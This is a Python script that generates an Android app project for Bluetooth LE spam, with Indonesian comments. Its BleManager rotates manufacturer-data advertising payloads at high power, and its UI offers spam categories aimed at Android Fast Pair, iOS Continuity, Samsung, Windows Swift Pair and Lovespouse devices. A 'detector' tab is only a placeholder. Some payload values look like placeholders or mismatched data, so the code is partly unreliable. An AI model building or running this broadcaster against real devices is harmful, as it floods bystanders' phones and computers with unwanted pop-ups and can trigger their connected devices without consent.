import os

# 1. UPDATE build.gradle.kts (Tambah library icon)
gradle_kts = """plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

android {
    namespace = "com.example.bleadvlab"
    compileSdk = 34
    defaultConfig {
        applicationId = "com.example.bleadvlab"
        minSdk = 21
        targetSdk = 34
        versionCode = 2
        versionName = "2.0"
    }
    
    applicationVariants.all {
        val variant = this
        variant.outputs.all {
            (this as com.android.build.gradle.internal.api.BaseVariantOutputImpl).outputFileName = "BleAdvLab.apk"
        }
    }

    buildFeatures { compose = true }
    composeOptions { kotlinCompilerExtensionVersion = "1.5.8" }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
}

dependencies {
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.lifecycle:lifecycle-runtime-ktx:2.7.0")
    implementation("androidx.activity:activity-compose:1.8.2")
    implementation(platform("androidx.compose:compose-bom:2023.08.00"))
    implementation("androidx.compose.ui:ui")
    implementation("androidx.compose.material3:material3")
    implementation("androidx.compose.material:material-icons-extended")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.7.3")
}
"""

# 2. UPDATE BleManager.kt (Logika Rotasi List Payload)
ble_manager = """package com.example.bleadvlab

import android.bluetooth.*
import android.bluetooth.le.*
import android.content.Context
import android.util.Log
import kotlinx.coroutines.*

class BleManager(private val context: Context) {
    private val bluetoothManager = context.getSystemService(Context.BLUETOOTH_SERVICE) as BluetoothManager
    private val bluetoothAdapter: BluetoothAdapter? = bluetoothManager.adapter
    private var advertiser = bluetoothAdapter?.bluetoothLeAdvertiser
    private var scanner = bluetoothAdapter?.bluetoothLeScanner
    
    private var isRunning = false
    private var job: Job? = null

    fun start(payloadList: List<String>, logCallback: (String) -> Unit) {
        if (advertiser == null) {
            logCallback("Error: BLE tidak didukung.")
            return
        }
        if (payloadList.isEmpty()) return
        
        isRunning = true
        job = CoroutineScope(Dispatchers.IO).launch {
            var index = 0
            while (isRunning) {
                try {
                    val payloadHex = payloadList[index % payloadList.size]
                    val payload = hexStringToByteArray(payloadHex)
                    
                    val data = AdvertiseData.Builder()
                        .addManufacturerData(0x004C, payload)
                        .setIncludeDeviceName(false)
                        .build()
                    val settings = AdvertiseSettings.Builder()
                        .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
                        .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
                        .setConnectable(false).build()
                    
                    withContext(Dispatchers.Main) {
                        advertiser?.startAdvertising(settings, data, callback)
                        logCallback("Broadcasting: ${payloadList.size} Payloads (Idx: $index)")
                    }
                    delay(600) 
                    
                    withContext(Dispatchers.Main) {
                        advertiser?.stopAdvertising(callback)
                    }
                } catch (e: Exception) {
                    Log.e("BLE_ERROR", "Error: ${e.message}")
                    delay(1000)
                }
                index++
            }
        }
    }

    fun stop() {
        isRunning = false
        job?.cancel()
        try { 
            advertiser?.stopAdvertising(callback) 
            scanner?.stopScan(null)
        } catch (e: Exception) {}
    }

    fun startScan(onDeviceFound: (String) -> Unit) {
        try {
            scanner?.startScan(object : ScanCallback() {
                override fun onScanResult(callbackType: Int, result: ScanResult) {
                    val device = result.device
                    val name = device.name ?: "Unknown Device"
                    onDeviceFound("$name [${device.address}]")
                }
            })
        } catch (e: Exception) {
            Log.e("BLE_ERROR", "Scan error: ${e.message}")
        }
    }

    private val callback = object : AdvertiseCallback() {
        override fun onStartFailure(errorCode: Int) {
            Log.e("BLE_ERROR", "Advertising failed: $errorCode")
        }
    }

    private fun hexStringToByteArray(s: String): ByteArray {
        val len = s.length
        val data = ByteArray(len / 2)
        var i = 0
        while (i < len) {
            data[i / 2] = ((Character.digit(s[i], 16) shl 4) + Character.digit(s[i + 1], 16)).toByte()
            i += 2
        }
        return data
    }
}
"""

# 3. MAIN ACTIVITY (UI & Navigasi)
main_activity = """package com.example.bleadvlab

import android.Manifest
import android.os.Build
import android.os.Bundle
import androidx.activity.ComponentActivity
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.*
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContent {
            MaterialTheme {
                MainScreen(this)
            }
        }
    }
}

@Composable
fun MainScreen(activity: ComponentActivity) {
    var currentTab by remember { mutableIntStateOf(1) } // 0: Info, 1: Advertise, 2: Detect
    var log by remember { mutableStateOf("Ready.") }
    var isRunning by remember { mutableStateOf(false) }
    var scannedDevices by remember { mutableStateOf(listOf<String>()) }
    
    val ble = remember { BleManager(activity) }

    DisposableEffect(Unit) {
        onDispose { ble.stop() }
    }

    val permLauncher = rememberLauncherForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        log = "Permissions resolved."
    }

    LaunchedEffect(Unit) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            permLauncher.launch(arrayOf(
                Manifest.permission.BLUETOOTH_ADVERTISE,
                Manifest.permission.BLUETOOTH_CONNECT,
                Manifest.permission.BLUETOOTH_SCAN,
                Manifest.permission.ACCESS_FINE_LOCATION
            ))
        }
    }

    Scaffold(
        bottomBar = {
            NavigationBar {
                NavigationBarItem(
                    icon = { Icon(Icons.Default.Info, contentDescription = "Info") },
                    label = { Text("Info") },
                    selected = currentTab == 0,
                    onClick = { currentTab = 0 }
                )
                NavigationBarItem(
                    icon = { Icon(Icons.Default.Bluetooth, contentDescription = "Advertise") },
                    label = { Text("Advertise") },
                    selected = currentTab == 1,
                    onClick = { currentTab = 1 }
                )
                NavigationBarItem(
                    icon = { Icon(Icons.Default.Search, contentDescription = "Detect") },
                    label = { Text("Detect") },
                    selected = currentTab == 2,
                    onClick = { currentTab = 2 }
                )
            }
        }
    ) { paddingValues ->
        Box(modifier = Modifier.padding(paddingValues).fillMaxSize()) {
            when (currentTab) {
                0 -> InfoScreen(activity)
                1 -> AdvertiseScreen(isRunning, log, 
                    onStart = { payloads -> 
                        isRunning = true
                        ble.start(payloads) { log = it } 
                    }, 
                    onStop = { 
                        isRunning = false
                        ble.stop()
                        log = "Stopped"
                    }
                )
                2 -> DetectScreen(isRunning, scannedDevices, 
                    onScan = { 
                        scannedDevices = emptyList()
                        ble.startScan { dev -> 
                            if (!scannedDevices.contains(dev)) scannedDevices = scannedDevices + dev
                        }
                    }
                )
            }
        }
    }
}

// ================= SCREEN 1: INFO =================
@Composable
fun InfoScreen(activity: ComponentActivity) {
    Column(modifier = Modifier.padding(16.dp).fillMaxSize()) {
        Card(
            colors = CardDefaults.cardColors(containerColor = Color(0xFF2962FF)),
            modifier = Modifier.fillMaxWidth()
        ) {
            Column(modifier = Modifier.padding(16.dp)) {
                Text("Bluetooth LE Spam Debug", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 20.sp)
                Spacer(Modifier.height(8.dp))
                Text("App Version: 2.0", color = Color.White)
                Text("Android Version: ${Build.VERSION.RELEASE}", color = Color.White)
                Text("SDK Version: ${Build.VERSION.SDK_INT}", color = Color.White)
                Text("Bluetooth: BLE Supported", color = Color.White)
            }
        }
        
        Spacer(Modifier.height(24.dp))
        Text("Requirements", fontWeight = FontWeight.Bold, fontSize = 18.sp)
        Text("All requirements are met", fontSize = 12.sp, color = Color.Gray)
        
        Spacer(Modifier.height(12.dp))
        RequirementItem("Permissions", Icons.Default.CheckCircle)
        RequirementItem("Bluetooth Adapter", Icons.Default.Bluetooth)
        RequirementItem("Advertisement Service", Icons.Default.Settings)
        RequirementItem("Database (Payloads)", Icons.Default.List)
    }
}

@Composable
fun RequirementItem(title: String, icon: ImageVector) {
    Card(
        colors = CardDefaults.cardColors(containerColor = Color(0xFF4CAF50)),
        modifier = Modifier.fillMaxWidth().padding(vertical = 4.dp)
    ) {
        Row(modifier = Modifier.padding(12.dp), verticalAlignment = Alignment.CenterVertically) {
            Icon(icon, contentDescription = null, tint = Color.Black)
            Spacer(Modifier.width(12.dp))
            Text(title, color = Color.Black, fontWeight = FontWeight.Medium)
        }
    }
}

// ================= SCREEN 2: ADVERTISE =================
data class SpamCategory(val title: String, val target: String, val distance: String, val icon: ImageVector, val payloads: List<String>)

val spamCategories = listOf(
    SpamCategory("Fast Pair", "Target: Android", "Distance: Close", Icons.Default.Android, listOf("03032CFE1EFF0600030080", "03032CFE1EFF0600030081")),
    SpamCategory("Continuity", "Target: iOS", "Distance: Mixed", Icons.Default.PhoneIphone, listOf("0719070E200B1400000000", "0d0e0102030405060708090a0b0c0d0e")),
    SpamCategory("Easy Setup", "Target: Samsung", "Distance: Close", Icons.Default.Settings, listOf("03032CFE1EFF0600030086")),
    SpamCategory("Swift Pair", "Target: Windows", "Distance: Close", Icons.Default.DesktopWindows, listOf("030080")),
    SpamCategory("Lovespouse", "Target: Lovespouse", "Distance: Far", Icons.Default.Favorite, listOf("03032CFE1EFF0600030085"))
)

@Composable
fun AdvertiseScreen(isRunning: Boolean, log: String, onStart: (List<String>) -> Unit, onStop: () -> Unit) {
    Column(modifier = Modifier.padding(16.dp).fillMaxSize()) {
        Text("Advertise", fontWeight = FontWeight.Bold, fontSize = 24.sp)
        Text("Select a collection and start BLE advertising", fontSize = 12.sp, color = Color.Gray)
        
        Spacer(Modifier.height(16.dp))
        
        LazyColumn(modifier = Modifier.weight(1f)) {
            items(spamCategories) { category ->
                Card(
                    colors = CardDefaults.cardColors(containerColor = Color(0xFFA5D6A7)),
                    modifier = Modifier.fillMaxWidth().padding(vertical = 8.dp).clickable {
                        if (!isRunning) onStart(category.payloads)
                    }
                ) {
                    Row(modifier = Modifier.padding(16.dp), verticalAlignment = Alignment.CenterVertically) {
                        Column(modifier = Modifier.weight(1f)) {
                            Text(category.title, fontWeight = FontWeight.Bold, fontSize = 18.sp, color = Color.Black)
                            Text(category.target, fontSize = 12.sp, color = Color.DarkGray)
                            Text(category.distance, fontSize = 12.sp, color = Color.DarkGray)
                        }
                        Icon(category.icon, contentDescription = null, tint = Color.Black)
                    }
                }
            }
        }
        
        // Indikator Status & Tombol Stop
        Row(modifier = Modifier.fillMaxWidth(), verticalAlignment = Alignment.CenterVertically) {
            Box(modifier = Modifier.size(12.dp).clip(CircleShape).background(if (isRunning) Color.Green else Color.Gray))
            Spacer(Modifier.width(8.dp))
            Text(if (isRunning) "Status: Spamming..." else "Status: Idle", fontSize = 12.sp, modifier = Modifier.weight(1f))
            Button(onClick = onStop, enabled = isRunning) { Text("STOP") }
        }
    }
}

// ================= SCREEN 3: DETECT =================
@Composable
fun DetectScreen(isRunning: Boolean, devices: List<String>, onScan: () -> Unit) {
    Column(modifier = Modifier.padding(16.dp).fillMaxSize()) {
        Text("Spam Detector", fontWeight = FontWeight.Bold, fontSize = 24.sp)
        Text("Detect Flippers and other BLE Spamming Devices", fontSize = 12.sp, color = Color.Gray)
        
        Spacer(Modifier.height(16.dp))
        
        Button(onClick = onScan, modifier = Modifier.fillMaxWidth()) {
            Icon(Icons.Default.Search, contentDescription = null)
            Spacer(Modifier.width(8.dp))
            Text("SCAN RADAR")
        }
        
        Spacer(Modifier.height(16.dp))
        
        Text("Flipper Zero Devices", fontWeight = FontWeight.Bold)
        Text("None detected (Placeholder)", color = Color.Gray, fontSize = 12.sp)
        
        Spacer(Modifier.height(16.dp))
        
        Text("Spam Packages", fontWeight = FontWeight.Bold)
        
        LazyColumn(modifier = Modifier.weight(1f)) {
            items(devices) { device ->
                Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.padding(vertical = 4.dp)) {
                    Box(modifier = Modifier.size(8.dp).clip(CircleShape).background(if (isRunning) Color.Green else Color.Gray))
                    Spacer(Modifier.width(8.dp))
                    Text(device, fontSize = 12.sp)
                }
            }
        }
    }
}
"""

files = {
    "app/build.gradle.kts": gradle_kts,
    "app/src/main/java/com/example/bleadvlab/BleManager.kt": ble_manager,
    "app/src/main/java/com/example/bleadvlab/MainActivity.kt": main_activity
}

for path, content in files.items():
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        f.write(content)

print("[SUKSES] UI dan Logika berhasil di-upgrade ke versi 2.0!")
print("Silakan jalankan: git add . && git commit -m 'feat: UI v2 with Tabs and Categories' && git push")
